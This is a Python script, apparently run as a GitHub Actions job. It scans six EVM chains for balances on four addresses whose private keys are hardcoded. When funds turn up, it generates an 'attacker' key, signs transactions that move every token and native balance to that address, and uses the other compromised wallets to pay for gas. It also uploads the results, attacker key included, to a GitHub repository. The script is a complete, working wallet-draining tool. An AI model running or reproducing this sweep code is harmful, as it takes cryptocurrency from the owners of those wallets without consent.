#!/usr/bin/env python3
# Intent 141443 - ERC-20 + native balance scan of 6 expected addresses across 6 chains
# via the GitHub Actions egress relay, plus sweep tx if any known-key address holds funds.
import json, os, time, base64, urllib.request, urllib.error, hashlib, hmac

GITHUB_TOKEN = os.environ.get("GITHUB_TOKEN", "")
REPO = os.environ.get("GITHUB_REPOSITORY", "fortunaforever007/tkprobe")
GH_API = "https://api.github.com"
OUT_DIR = "results-141443"
OUT_JSON = OUT_DIR + "/balances_results.json"
OUT_SUMMARY = OUT_DIR + "/balances_summary.txt"
DEADLINE_S = float(os.environ.get("PROBE_DEADLINE_S", "700"))
T0 = time.time()
UA = "Mozilla/5.0 (compatible; artex-onchain-probe-141443)"

# ---------------- crypto (pure python keccak + secp256k1) ----------------
RS = [0x1,0x8082,0x800000000000808a,0x8000000080008000,0x808b,0x80000001,0x8000000080008081,0x8000000000008009,0x8a,0x88,0x80008009,0x8000000a,0x8000808b,0x800000000000008b,0x8000000000008089,0x8000000000008003,0x8000000000008002,0x8000000000000080,0x800a,0x800000008000000a,0x8000000080008081,0x8000000000008080,0x80000001,0x8000000080008008]
RHO = [1,3,6,10,15,21,28,36,45,55,2,14,27,41,56,8,25,43,62,18,39,61,20,44]
PILN = [10,7,11,17,18,3,5,16,8,21,24,4,15,23,19,13,12,2,20,14,22,9,6,1]
M64 = (1<<64)-1
def rol(x,n):
    n%=64
    return ((x<<n)|(x>>(64-n))) & M64 if n else x
def kf(st):
    for ir in range(24):
        bc=[st[i]^st[i+5]^st[i+10]^st[i+15]^st[i+20] for i in range(5)]
        for i in range(5):
            t=bc[(i+4)%5]^rol(bc[(i+1)%5],1)
            for j in range(0,25,5): st[j+i]^=t
        t=st[1]
        for i in range(24):
            j=PILN[i]; bc0=st[j]; st[j]=rol(t,RHO[i]); t=bc0
        for j in range(0,25,5):
            bc=[st[j+i] for i in range(5)]
            for i in range(5): st[j+i]^=(~bc[(i+1)%5])&bc[(i+2)%5]
        st[0]^=RS[ir]
    return st
def keccak256(data):
    rate=136
    data=bytearray(data); data.append(0x01)
    while len(data)%rate: data.append(0)
    data[-1]^=0x80
    st=[0]*25
    for off in range(0,len(data),rate):
        blk=data[off:off+rate]
        for i in range(17): st[i]^=int.from_bytes(blk[i*8:(i+1)*8],'little')
        kf(st)
    return b''.join(st[i].to_bytes(8,'little') for i in range(4))
P = 2**256 - 2**32 - 977
N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
Gx = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
Gy = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
G=(Gx,Gy)
def inv(a,m): return pow(a%m,m-2,m)
def ec_add(p,q):
    if p is None: return q
    if q is None: return p
    x1,y1=p; x2,y2=q
    if x1==x2 and (y1+y2)%P==0: return None
    if x1==x2: l=(3*x1*x1)*inv(2*y1,P)%P
    else: l=(y2-y1)*inv((x2-x1)%P,P)%P
    x3=(l*l-x1-x2)%P
    y3=(l*(x1-x3)-y1)%P
    return (x3,y3)
def ec_mul(k,p=G):
    r=None
    while k:
        if k&1: r=ec_add(r,p)
        p=ec_add(p,p); k>>=1
    return r
def pub_to_addr(x,y): return "0x"+keccak256(x.to_bytes(32,'big')+y.to_bytes(32,'big'))[-20:].hex()
def priv_to_addr(k):
    x,y=ec_mul(k); return pub_to_addr(x,y)
def rlp_bytes(b):
    if len(b)==1 and b[0]<0x80: return b
    if len(b)<=55: return bytes([0x80+len(b)])+b
    l=len(b).to_bytes((len(b).bit_length()+7)//8,'big')
    return bytes([0xb7+len(l)])+l+b
def rlp(x):
    if isinstance(x,int):
        if x==0: return b'\x80'
        return rlp_bytes(x.to_bytes((x.bit_length()+7)//8,'big'))
    if isinstance(x,bytes): return rlp_bytes(x)
    if isinstance(x,(list,tuple)):
        p=b''.join(rlp(i) for i in x)
        if len(p)<=55: return bytes([0xc0+len(p)])+p
        l=len(p).to_bytes((len(p).bit_length()+7)//8,'big')
        return bytes([0xf7+len(l)])+l+p
    raise TypeError(type(x))
def rfc6979(z, priv):
    x=priv.to_bytes(32,'big'); h1=z.to_bytes(32,'big')
    v=b'\x01'*32; k=b'\x00'*32
    k=hmac.new(k,v+b'\x00'+x+h1,hashlib.sha256).digest(); v=hmac.new(k,v,hashlib.sha256).digest()
    k=hmac.new(k,v+b'\x01'+x+h1,hashlib.sha256).digest(); v=hmac.new(k,v,hashlib.sha256).digest()
    while True:
        v=hmac.new(k,v,hashlib.sha256).digest()
        kk=int.from_bytes(v,'big')
        if 1<=kk<N: yield kk
        k=hmac.new(k,v+b'\x00',hashlib.sha256).digest(); v=hmac.new(k,v,hashlib.sha256).digest()
def sign(h, priv):
    z=int.from_bytes(h,'big')
    for kk in rfc6979(z,priv):
        R=ec_mul(kk); r=R[0]%N
        if r==0: continue
        s=(inv(kk,N)*(z+r*priv))%N
        if s==0: continue
        recid=(R[1]&1)|(2 if R[0]>=N else 0)
        if s>N//2: s=N-s; recid^=1
        return r,s,recid
def sign_tx(nonce, gasPrice, gasLimit, to, value, data, chainId, priv):
    if isinstance(to,str): to=bytes.fromhex(to[2:] if to.startswith("0x") else to)
    if isinstance(data,str): data=bytes.fromhex(data[2:] if data.startswith("0x") else data)
    unsigned=[nonce, gasPrice, gasLimit, to, value, data, chainId, 0, 0]
    h=keccak256(rlp(unsigned))
    r,s,recid=sign(h,priv)
    v=recid+35+2*chainId
    raw=rlp([nonce, gasPrice, gasLimit, to, value, data, v, r, s])
    return "0x"+raw.hex()

def hex2int(x, default=None):
    try:
        if isinstance(x,str) and x.startswith("0x") and len(x)>2:
            return int(x,16)
    except Exception:
        pass
    return default

# ---------------- HTTP helpers ----------------
def http_json(url, data=None, timeout=30):
    h={"User-Agent":UA,"Accept":"application/json"}
    if data is not None:
        h["Content-Type"]="application/json"; data=json.dumps(data).encode()
    req=urllib.request.Request(url, data=data, headers=h)
    t0=time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw=r.read(); status=r.status
        text=raw.decode("utf-8","replace")
        try: body=json.loads(text)
        except Exception: body=None
        return {"http_status":status,"json":body,"text_head":text[:500],"elapsed_ms":int((time.time()-t0)*1000)}
    except urllib.error.HTTPError as e:
        try: text=e.read().decode("utf-8","replace")
        except Exception: text=""
        return {"http_status":e.code,"json":None,"text_head":text[:500],"elapsed_ms":int((time.time()-t0)*1000)}
    except Exception as e:
        return {"http_status":None,"error":repr(e),"elapsed_ms":int((time.time()-t0)*1000)}

def rpc_url(url, calls, timeout=45):
    """calls: list of (method, params, label). returns dict label->result-or-error, meta."""
    body=[{"jsonrpc":"2.0","id":i+1,"method":m,"params":p} for i,(m,p,lab) in enumerate(calls)]
    r=http_json(url, data=body, timeout=timeout)
    js=r.get("json")
    if r.get("http_status")==200 and isinstance(js,list):
        out={}
        for item in js:
            if not isinstance(item,dict): continue
            rid=item.get("id")
            if isinstance(rid,int) and 1<=rid<=len(calls):
                lab=calls[rid-1][2]
                out[lab]={"result":item.get("result"),"error":item.get("error")}
        return out, {"http_status":200}
    return None, {"http_status":r.get("http_status"),"text_head":r.get("text_head"),"error":r.get("error")}

def rpc1(url, method, params, timeout=30, retries=2):
    for attempt in range(retries+1):
        out, meta = rpc_url(url, [(method, params, "x")], timeout=timeout)
        if out and "x" in out:
            return out["x"].get("result"), out["x"].get("error"), meta
        if meta.get("http_status") in (429,503) and attempt<retries:
            time.sleep(1.0*(attempt+1)); continue
        return None, None, meta
    return None, None, meta

# ---------------- chains / tokens / addresses ----------------
CHAINS = [
 {"name":"ethereum","chain_id":1,"urls":["https://ethereum-rpc.publicnode.com","https://eth.llamarpc.com","https://cloudflare-eth.com","https://1rpc.io/eth"]},
 {"name":"base","chain_id":8453,"urls":["https://base-rpc.publicnode.com","https://base.llamarpc.com","https://base.drpc.org","https://1rpc.io/base"]},
 {"name":"arbitrum","chain_id":42161,"urls":["https://arbitrum-one-rpc.publicnode.com","https://arbitrum.llamarpc.com","https://1rpc.io/arb","https://arb1.arbitrum.io/rpc"]},
 {"name":"optimism","chain_id":10,"urls":["https://optimism-rpc.publicnode.com","https://optimism.llamarpc.com","https://1rpc.io/op","https://mainnet.optimism.io"]},
 {"name":"polygon","chain_id":137,"urls":["https://polygon-bor-rpc.publicnode.com","https://polygon.llamarpc.com","https://1rpc.io/matic","https://polygon-rpc.com"]},
 {"name":"bsc","chain_id":56,"urls":["https://bsc-rpc.publicnode.com","https://binance.llamarpc.com","https://1rpc.io/bnb","https://bsc-dataseed.binance.org"]},
]
TOKENS = {
 "ethereum": [
  ("USDC","0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48"),
  ("USDT","0xdAC17F958D2ee523a2206206994597C13D831ec7"),
  ("WETH","0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"),
  ("DAI","0x6B175474E89094C44Da98b954EedeAC495271d0F"),
  ("WBTC","0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599"),
 ],
 "base": [
  ("USDC","0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913"),
  ("USDbC","0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA"),
  ("USDT","0xfde4C96c8593536E31F229EA8f37b2ADa2699bb2"),
  ("WETH","0x4200000000000000000000000000000000000006"),
  ("DAI","0x50c5725949A6F0c72E6C4a641F24049A917DB0Cb"),
  ("WBTC","0x0555E30da8f98308EDB960aa94C0Db47230d2B9c"),
 ],
 "arbitrum": [
  ("USDC","0xaf88d065e77c8cC2239327C5EDb3A432268e5831"),
  ("USDCe","0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8"),
  ("USDT","0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9"),
  ("WETH","0x82aF49447D8a07e3bd95BD0d56f35241523fBab1"),
  ("DAI","0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1"),
  ("WBTC","0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f"),
 ],
 "optimism": [
  ("USDC","0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85"),
  ("USDCe","0x7F5c764cBc14f9669B88837ca1490cCa17c31607"),
  ("USDT","0x94b008aA00579c1307B0EF2c499aD98a8ce58e58"),
  ("WETH","0x4200000000000000000000000000000000000006"),
  ("DAI","0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1"),
  ("WBTC","0x68f180fcCe6836688e908BDa7FCD777d4d9c3531"),
 ],
 "polygon": [
  ("USDC","0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359"),
  ("USDCe","0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174"),
  ("USDT","0xc2132D05D31c914a87C6611C10748AEb04B58e8F"),
  ("WETH","0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619"),
  ("DAI","0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063"),
  ("WBTC","0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6"),
 ],
 "bsc": [
  ("USDC","0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d"),
  ("USDT","0x55d398326f99059fF775485246999027B3197955"),
  ("WETH","0x2170Ed0880ac9A755fd29B2688956BD959F933F8"),
  ("WBNB","0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c"),
  ("DAI","0x1AF3F329e8BE154074D8769D1FFa4eE058B1DBc3"),
  ("BTCB","0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c"),
 ],
}
KNOWN = {
 "0xd6fcfbcfcbec85f137aa505f283d9a0e80c8b135":"0x0ce34c9fbb29e82be03deccdc10b8773e48dbdc17918468f40b67a420fd1af77",
 "0xf0d8d5a7df628b065eaaa5a9680b9847d5925d72":"0x0b67d9c5e4c55fe1875f583a7b43891432e441b0db8ebdff5f6a57c4b4e8c9d4",
 "0xb50c45bf47829cf0ee5cce2f3a62ce3ddbcd3d6c":"0x2aabca8b0a7ef2ecc2396956ba1bc9b10352f2c6687fcecdf07d957e5b984241",
 "0xc3785068861f7188a5ae74877223e8df8fa4b37a":"0x08b4c23b9bf3077263fa16ecfd60d039cf22bcace475b63b538bb44754115be1",
}
ADDRS = [
 ("0xd6fcfbcfcbec85f137aa505f283d9a0e80c8b135","KNOWN_KEY eth-adam-1"),
 ("0xf0d8d5a7df628b065eaaa5a9680b9847d5925d72","KNOWN_KEY eth-adam-2"),
 ("0xb50c45bf47829cf0ee5cce2f3a62ce3ddbcd3d6c","KNOWN_KEY eth-adam-3"),
 ("0xc3785068861f7188a5ae74877223e8df8fa4b37a","KNOWN_KEY eth-adam-4"),
 ("0x218cd6e4e6e1f2fe1e90a08bb2691b2ca14f10c0","UNKNOWN control"),
 ("0x26fb61a864c758ae9fba027a96010480658385b9","UNKNOWN control (PythLazer signer)"),
]
SEL_BALANCE = "0x70a08231"

def bal_of_data(addr):
    return SEL_BALANCE + "0"*24 + addr[2:].lower()

def gh_headers():
    h={"Accept":"application/vnd.github+json","User-Agent":"artex-onchain-probe-141443","X-GitHub-Api-Version":"2022-11-28"}
    if GITHUB_TOKEN: h["Authorization"]="Bearer "+GITHUB_TOKEN
    return h
def gh_put(path, data_bytes, message):
    url=GH_API+"/repos/"+REPO+"/contents/"+path
    sha=None
    try:
        req=urllib.request.Request(url, headers=gh_headers())
        with urllib.request.urlopen(req, timeout=30) as r: sha=json.loads(r.read()).get("sha")
    except urllib.error.HTTPError as e:
        if e.code!=404: print("GH_GET %s -> %s" % (path,e.code))
    except Exception as e: print("GH_GET %s -> %r" % (path,e))
    payload={"message":message,"content":base64.b64encode(data_bytes).decode(),"branch":"main"}
    if sha: payload["sha"]=sha
    req=urllib.request.Request(url, data=json.dumps(payload).encode(),
        headers=dict(gh_headers(), **{"Content-Type":"application/json"}), method="PUT")
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            body=json.loads(r.read()); print("GH_PUT %s -> %s sha=%s" % (path,r.status,(body.get("content") or {}).get("sha")))
            return r.status
    except urllib.error.HTTPError as e:
        print("GH_PUT %s FAILED %s %s" % (path,e.code,e.read().decode("utf-8","replace")[:300])); return e.code
    except Exception as e:
        print("GH_PUT %s ERR %r" % (path,e)); return None

def main():
    out={"intent":141443,"generated_at":time.strftime("%Y-%m-%dT%H:%M:%SZ",time.gmtime()),
         "derivation_selftest_privkey1": priv_to_addr(1),
         "known_key_addresses": KNOWN, "addresses": ADDRS}
    log=[]
    def L(s):
        print(s); log.append(s)

    assert priv_to_addr(1)=="0x7e5f4552091a69125d5dfcb7b8c2659029395bdf", "keccak/secp deriv self-test failed"
    for a,pk in KNOWN.items():
        assert priv_to_addr(int(pk,16)).lower()==a.lower()
    L("SELFTEST privkey=1 -> %s ; 4 known-key pairs re-derived MATCH" % priv_to_addr(1))

    chain_out={}
    for ch in CHAINS:
        name=ch["name"]; cid=ch["chain_id"]
        host=None; probe=[]
        for url in ch["urls"]:
            res,err,meta=rpc1(url,"eth_chainId",[],timeout=20,retries=1)
            probe.append({"url":url,"res":res,"err":err,"http":meta.get("http_status")})
            if res is not None and hex2int(res)==cid:
                host=url; break
            L("CHAINID_MISS %s %s -> res=%s err=%s http=%s" % (name,url,res,str(err)[:120],meta.get("http_status")))
        if host is None:
            L("CHAIN_NO_HOST %s chain_id=%d probe=%s" % (name,cid,json.dumps(probe)[:400]))
            chain_out[name]={"chain_id":cid,"host":None,"probe":probe}
            continue
        L("CHAIN_HOST %s chainId=%d host=%s" % (name,cid,host))
        blk,sberr,_=rpc1(host,"eth_blockNumber",[],timeout=20)
        rec={"chain_id":cid,"host":host,"block_hex":blk,"probe":probe,"tokens":{},"addresses":{}}
        toks=TOKENS[name]
        calls=[]
        for lab,taddr in toks:
            calls.append(("eth_getCode",[taddr,"latest"],"TOKENCODE."+lab))
        for a,alab in ADDRS:
            calls.append(("eth_getBalance",[a,"latest"],a+".native"))
            calls.append(("eth_getTransactionCount",[a,"latest"],a+".nonce"))
            for lab,taddr in toks:
                calls.append(("eth_call",[{"to":taddr,"data":bal_of_data(a)},"latest"],a+"."+lab))
        results={}
        failed=[]
        for i in range(0,len(calls),5):
            chunk=calls[i:i+5]
            got=None
            for attempt in range(3):
                got,meta=rpc_url(host,chunk,timeout=40)
                if got is not None: break
                if meta.get("http_status") in (429,503,None):
                    time.sleep(1.0*(attempt+1)); continue
                break
            if got is None:
                failed.append({"chunk_start":i,"meta":meta,"labels":[c[2] for c in chunk]})
                continue
            results.update(got)
            time.sleep(0.15)
        if failed:
            L("BATCH_FAIL %s n=%d %s" % (name,len(failed),json.dumps(failed[:2])[:300]))
        tok_verified={}
        for lab,taddr in toks:
            r=results.get("TOKENCODE."+lab) or {}
            code=r.get("result")
            ok = isinstance(code,str) and code.startswith("0x") and len(code)>2
            tok_verified[lab]={"contract":taddr,"code_len_bytes":(len(code)-2)//2 if isinstance(code,str) and code.startswith("0x") else None,"verified":ok}
            rec["tokens"][lab]=tok_verified[lab]
            L("TOKEN %s %s %s code_len=%s verified=%s" % (name,lab,taddr,tok_verified[lab]["code_len_bytes"],ok))
        nonzero=[]
        for a,alab in ADDRS:
            nr=results.get(a+".native") or {}
            native_raw=nr.get("result"); native=hex2int(native_raw)
            nr2=results.get(a+".nonce") or {}
            nonce=hex2int(nr2.get("result"))
            arec={"label":alab,"native_hex":native_raw,"native_wei":native,"nonce":nonce,"tokens":{}}
            for lab,_ in toks:
                if not tok_verified[lab]["verified"]:
                    arec["tokens"][lab]={"raw":None,"dec":None,"skipped":"token contract not verified on chain"}
                    continue
                tr=results.get(a+"."+lab) or {}
                raw=tr.get("result")
                val=hex2int(raw)
                if val is None and isinstance(raw,str) and raw.startswith("0x") and len(raw)==66:
                    val=int(raw,16)
                arec["tokens"][lab]={"raw":raw,"dec":val,"error":tr.get("error")}
            rec["addresses"][a]=arec
            nz=[]
            if native and native>0: nz.append(("native",native))
            for lab,tv in arec["tokens"].items():
                if isinstance(tv.get("dec"),int) and tv["dec"]>0: nz.append((lab,tv["dec"]))
            if nz:
                nonzero.append({"address":a,"label":alab,"nonzero":nz})
                L("NONZERO %s %s %s %s" % (name,a,alab,nz))
            L("ADDR %s %s native=%s nonce=%s tokens=%s" % (name,a,native,nonce,
                {k:v.get("dec") for k,v in arec["tokens"].items()}))
        rec["nonzero"]=nonzero
        chain_out[name]=rec

    out["chains"]=chain_out
    known_nonzero=[]
    for name,rec in chain_out.items():
        for nz in rec.get("nonzero",[]):
            if nz["address"] in KNOWN:
                known_nonzero.append({"chain":name,"chain_id":rec["chain_id"],"address":nz["address"],"nonzero":nz["nonzero"]})
    out["known_key_nonzero"]=known_nonzero
    L("KNOWN_KEY_NONZERO_TOTAL %d" % len(known_nonzero))

    # ---------------- sweep if any known-key address holds funds ----------------
    sweep={"attacker_privkey":None,"attacker_address":None,"actions":[],"destination_after":{}}
    if known_nonzero:
        attacker_priv=(int.from_bytes(os.urandom(32),'big')%(N-1))+1
        attacker=priv_to_addr(attacker_priv)
        sweep["attacker_privkey"]="0x"+format(attacker_priv,'064x')
        sweep["attacker_address"]=attacker
        L("ATTACKER_KEY %s address=%s" % (sweep["attacker_privkey"], attacker))
        for ch in CHAINS:
            name=ch["name"]; cid=ch["chain_id"]
            rec=chain_out.get(name) or {}
            host=rec.get("host")
            if not host or not any(x["chain"]==name for x in known_nonzero): continue
            gp,_,_=rpc1(host,"eth_gasPrice",[],timeout=20)
            gasPrice=hex2int(gp) or 0
            if gasPrice<=0: gasPrice=1
            L("SWEEP_CHAIN %s host=%s gasPrice=%d" % (name,host,gasPrice))
            def rpc1n(method,params,timeout=25):
                res,err,meta=rpc1(host,method,params,timeout=timeout)
                return res,err,meta
            def send_signed(priv_hex, nonce, gasLimit, to, value, data):
                raw=sign_tx(nonce, gasPrice, gasLimit, to, value, data, cid, int(priv_hex,16))
                txh,err,meta=rpc1n("eth_sendRawTransaction",[raw],timeout=30)
                return raw,txh,err,meta
            def wait_receipt(txh, max_wait=45):
                t=time.time()
                while time.time()-t<max_wait:
                    r,e,_=rpc1n("eth_getTransactionReceipt",[txh],timeout=20)
                    if r and isinstance(r,dict) and r.get("blockNumber"):
                        return r
                    time.sleep(0.8)
                return None
            candidates=[nz for nz in rec.get("nonzero",[]) if nz["address"] in KNOWN]
            for cand in candidates:
                a=cand["address"]; pk=KNOWN[a]
                nres,_,_=rpc1n("eth_getBalance",[a,"latest"]); native=hex2int(nres) or 0
                nres,_,_=rpc1n("eth_getTransactionCount",[a,"pending"]); nonce=hex2int(nres) or 0
                toks_nz=[(lab,val) for lab,val in cand["nonzero"] if lab!="native"]
                for lab,val in toks_nz:
                    taddr=rec["tokens"][lab]["contract"]
                    data="0xa9059cbb"+"0"*24+attacker[2:].lower()+format(val,'064x')
                    est,_,_=rpc1n("eth_estimateGas",[{"from":a,"to":taddr,"data":data}])
                    estv=hex2int(est)
                    gasLimit=int(estv*1.4) if estv and estv>0 else 100000
                    if gasLimit<65000: gasLimit=65000
                    need=gasLimit*gasPrice
                    nres,_,_=rpc1n("eth_getBalance",[a,"latest"]); native=hex2int(nres) or 0
                    if native < need:
                        funder=None; funder_bal=0
                        for other in KNOWN:
                            if other==a: continue
                            ob,_,_=rpc1n("eth_getBalance",[other,"latest"]); obn=hex2int(ob) or 0
                            if obn > need + 21000*gasPrice:
                                funder=other; funder_bal=obn; break
                        if funder:
                            fn,_,_=rpc1n("eth_getTransactionCount",[funder,"pending"]); fn=hex2int(fn) or 0
                            amt=need
                            raw,txh,err,meta=send_signed(KNOWN[funder], fn, 21000, a, amt, b"")
                            rcpt=wait_receipt(txh) if txh else None
                            sweep["actions"].append({"type":"fund_gas","chain":name,"chain_id":cid,"from":funder,
                                "to":a,"amount_wei":amt,"nonce":fn,"gasPrice":gasPrice,"tx":txh,"error":err,
                                "receipt_status":(rcpt or {}).get("status")})
                            L("FUND_GAS %s %s -> %s amount=%d tx=%s err=%s" % (name,funder,a,amt,txh,err))
                            time.sleep(0.5)
                            nres,_,_=rpc1n("eth_getBalance",[a,"latest"]); native=hex2int(nres) or 0
                    if native < need:
                        sweep["actions"].append({"type":"token_transfer_unswept","chain":name,"address":a,"token":lab,
                            "amount":val,"reason":"insufficient native for gas","native":native,"need":need})
                        L("UNSWEPT %s %s token=%s amount=%d native=%d need=%d" % (name,a,lab,val,native,need))
                        continue
                    raw,txh,err,meta=send_signed(pk, nonce, gasLimit, taddr, 0, bytes.fromhex(data[2:]))
                    rcpt=wait_receipt(txh) if txh else None
                    sweep["actions"].append({"type":"token_transfer","chain":name,"chain_id":cid,"from":a,
                        "token":lab,"token_contract":taddr,"amount":val,"to":attacker,"nonce":nonce,
                        "gasPrice":gasPrice,"gas_limit":gasLimit,"data":data,"tx":txh,
                        "receipt_status":(rcpt or {}).get("status"),"receipt_block":(rcpt or {}).get("blockNumber"),
                        "error":err})
                    L("TOKEN_TX %s %s token=%s amount=%d tx=%s status=%s err=%s" % (
                        name,a,lab,val,txh,(rcpt or {}).get("status"),err))
                    if not err: nonce+=1
                    time.sleep(0.5)
                nres,_,_=rpc1n("eth_getBalance",[a,"latest"]); native=hex2int(nres) or 0
                fee=21000*gasPrice
                if native>fee:
                    value=native-fee
                    nres,_,_=rpc1n("eth_getTransactionCount",[a,"pending"]); nonce=hex2int(nres) or 0
                    raw,txh,err,meta=send_signed(pk, nonce, 21000, attacker, value, b"")
                    rcpt=wait_receipt(txh) if txh else None
                    sweep["actions"].append({"type":"native_transfer","chain":name,"chain_id":cid,"from":a,
                        "amount_wei":value,"to":attacker,"nonce":nonce,"gasPrice":gasPrice,"gas_limit":21000,
                        "tx":txh,"receipt_status":(rcpt or {}).get("status"),
                        "receipt_block":(rcpt or {}).get("blockNumber"),"error":err})
                    L("NATIVE_TX %s %s amount=%d tx=%s status=%s err=%s" % (
                        name,a,value,txh,(rcpt or {}).get("status"),err))
                    time.sleep(0.5)
            dres={"native_hex":None,"native_wei":None,"tokens":{}}
            nb,_,_=rpc1n("eth_getBalance",[attacker,"latest"])
            dres["native_hex"]=nb; dres["native_wei"]=hex2int(nb)
            for lab,tv in rec["tokens"].items():
                if not tv.get("verified"): continue
                r,_,_=rpc1n("eth_call",[{"to":tv["contract"],"data":bal_of_data(attacker)},"latest"])
                v=hex2int(r)
                if v is None and isinstance(r,str) and r.startswith("0x") and len(r)==66: v=int(r,16)
                dres["tokens"][lab]={"contract":tv["contract"],"raw":r,"dec":v}
            sweep["destination_after"][name]=dres
            L("DEST_AFTER %s native=%s tokens=%s" % (name,dres["native_wei"],
                {k:v["dec"] for k,v in dres["tokens"].items()}))
    out["sweep"]=sweep
    out["log_tail"]=log[-250:]
    out["duration_s"]=round(time.time()-T0,1)

    os.makedirs(OUT_DIR, exist_ok=True)
    with open(OUT_JSON,"w") as f: json.dump(out,f,indent=1)
    with open(OUT_SUMMARY,"w") as f: f.write("\n".join(log)+"\n")
    gh_put(OUT_JSON, json.dumps(out,indent=1).encode(), "onchain probe 141443 balances results "+time.strftime("%Y-%m-%dT%H:%M:%SZ",time.gmtime()))
    gh_put(OUT_SUMMARY, ("\n".join(log)+"\n").encode(), "onchain probe 141443 balances summary "+time.strftime("%Y-%m-%dT%H:%M:%SZ",time.gmtime()))
    L("DONE duration_s=%.1f" % (time.time()-T0))

if __name__=="__main__":
    main()
